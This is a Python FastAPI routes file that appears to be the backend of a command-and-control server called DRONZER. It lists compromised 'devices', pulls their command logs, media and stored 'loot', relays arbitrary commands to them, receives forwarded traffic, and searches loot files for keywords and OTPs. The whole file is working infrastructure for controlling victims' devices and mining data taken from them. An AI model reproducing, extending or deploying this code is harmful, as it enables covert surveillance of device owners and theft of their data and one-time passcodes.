"""
Device Management, Telemetry & Target Receiver Routes for DRONZER Server.
Handles device listing, per-device SQLite log/media queries, and receiving forwarded traffic.
"""

import logging
from datetime import datetime, timezone
from typing import Optional, Any
from fastapi import APIRouter, Query, Request, HTTPException
from pydantic import BaseModel, Field

from src.vault import db
from src.vault.storage import storage_manager
from src.core.websocket_manager import ws_manager
from src.core.config import LOOT_DIR

logger = logging.getLogger("dronzer_devices")
router = APIRouter()


@router.get("/api/devices", tags=["Devices"])
async def list_devices():
    """Returns all registered devices from SQLite and currently connected active sessions."""
    all_devs = db.get_all_devices()
    return {
        "connected_count": len(ws_manager.device_connections),
        "total_registered": len(all_devs),
        "active_ids": list(ws_manager.device_connections.keys()),
        "devices": all_devs,
    }


@router.get("/api/devices/{device_id}/logs", tags=["Devices"])
async def get_device_logs(device_id: str, limit: int = Query(100, ge=1, le=500)):
    """Retrieves command logs and text outputs from SQLite for a specific device."""
    logs = db.get_device_logs(device_id=device_id, limit=limit)
    return {"device_id": device_id, "count": len(logs), "logs": logs}


@router.get("/api/devices/{device_id}/media", tags=["Devices"])
async def get_device_media(device_id: str, limit: int = Query(100, ge=1, le=500)):
    """Retrieves uploaded media records from SQLite for a specific device."""
    media = db.get_device_media(device_id=device_id, limit=limit)
    return {"device_id": device_id, "count": len(media), "media": media}


@router.get("/api/devices/{device_id}/loot", tags=["Devices"])
async def get_device_loot(device_id: str):
    """
    Retrieves complete structured inventory of stored loot files for a device,
    distinguishing between current latest output and older archived history outputs.
    """
    if storage_manager:
        return storage_manager.get_device_loot_summary(device_id)
    return {"device_id": device_id, "error": "Storage manager unavailable"}


@router.get("/api/devices/{device_id}/output/latest", tags=["Devices"])
async def get_device_latest_outputs_route(device_id: str):
    """Retrieves the most recent command output for each executed command on this device."""
    latest = db.get_device_latest_outputs(device_id)
    return {"device_id": device_id, "total_commands": len(latest), "latest_outputs": latest}


class PeerRelayRequest(BaseModel):
    payload: Any = Field(..., description="Arbitrary text, JSON, or command payload to forward to target device")
    message_type: str = Field("peer_message", description="Envelope message type, e.g. peer_message, command, sync")


@router.post("/api/devices/{from_device}/relay/{target_device}", tags=["Peer Relay"])
async def relay_device_to_device(from_device: str, target_device: str, req: PeerRelayRequest):
    """
    Direct client-to-client relay endpoint.
    Allows one client (or test tool/operator) to communicate directly with another connected
    device through the server's WebSocket pool without any external cloud infrastructure.
    """
    result = await ws_manager.relay_message(
        from_device=from_device,
        target_device=target_device,
        payload=req.payload,
        message_type=req.message_type,
    )
    if result.get("status") == "undelivered":
        raise HTTPException(status_code=404, detail=result.get("error"))
    return result


@router.post("/api/{device_id}", tags=["Target Receiver"])
async def dynamic_target_receiver_endpoint(request: Request, device_id: str):
    """Dynamic target server endpoint that receives forwarded HTTP requests tagged by device ID."""
    return await _process_received_payload(request, device_id=device_id)


async def _process_received_payload(request: Request, device_id: Optional[str] = None):
    try:
        body = await request.json()
    except Exception:
        body = (await request.body()).decode("utf-8", errors="ignore")

    eff_device = device_id or (body.get("device_id") if isinstance(body, dict) else "unknown")
    received_at = datetime.now(timezone.utc).isoformat()
    cmd = body.get("command", "unknown") if isinstance(body, dict) else "raw"

    logger.debug(f"Target Receiver received forwarded HTTP request for device '{eff_device}' [command: '!{cmd}']")
    return {"status": "received", "device_id": eff_device, "command": cmd, "timestamp": received_at}


class LootSearchRequest(BaseModel):
    query: str
    device_id: Optional[str] = None
    category: Optional[str] = None
    max_matches: int = 30


@router.post("/api/loot/search", tags=["Loot"])
async def search_loot_files_endpoint(req: LootSearchRequest):
    """Searches text loot files on VPS disk for keywords, OTPs, or patterns."""
    from pathlib import Path
    clean_query = req.query.lower().strip()
    if not clean_query:
        return {"query": req.query, "matches_count": 0, "matches": []}

    matches = []
    base_dir = Path(LOOT_DIR)
    search_dirs = [base_dir / req.device_id] if req.device_id else [p for p in base_dir.iterdir() if p.is_dir()]

    for dev_path in search_dirs:
        if not dev_path.exists():
            continue
        cur_dev = dev_path.name
        for txt_file in dev_path.rglob("*.txt"):
            rel_path = txt_file.relative_to(dev_path).as_posix()
            if req.category and not rel_path.startswith(req.category):
                continue
            if "archive/" in rel_path:
                continue
            try:
                lines = txt_file.read_text(encoding="utf-8", errors="replace").splitlines()
                for line_no, line in enumerate(lines, start=1):
                    if clean_query in line.lower():
                        matches.append({
                            "device_id": cur_dev,
                            "file": rel_path,
                            "line_number": line_no,
                            "match": line.strip()[:200],
                        })
                        if len(matches) >= req.max_matches:
                            return {"query": req.query, "matches_count": len(matches), "matches": matches}
            except Exception:
                continue

    return {"query": req.query, "matches_count": len(matches), "matches": matches}
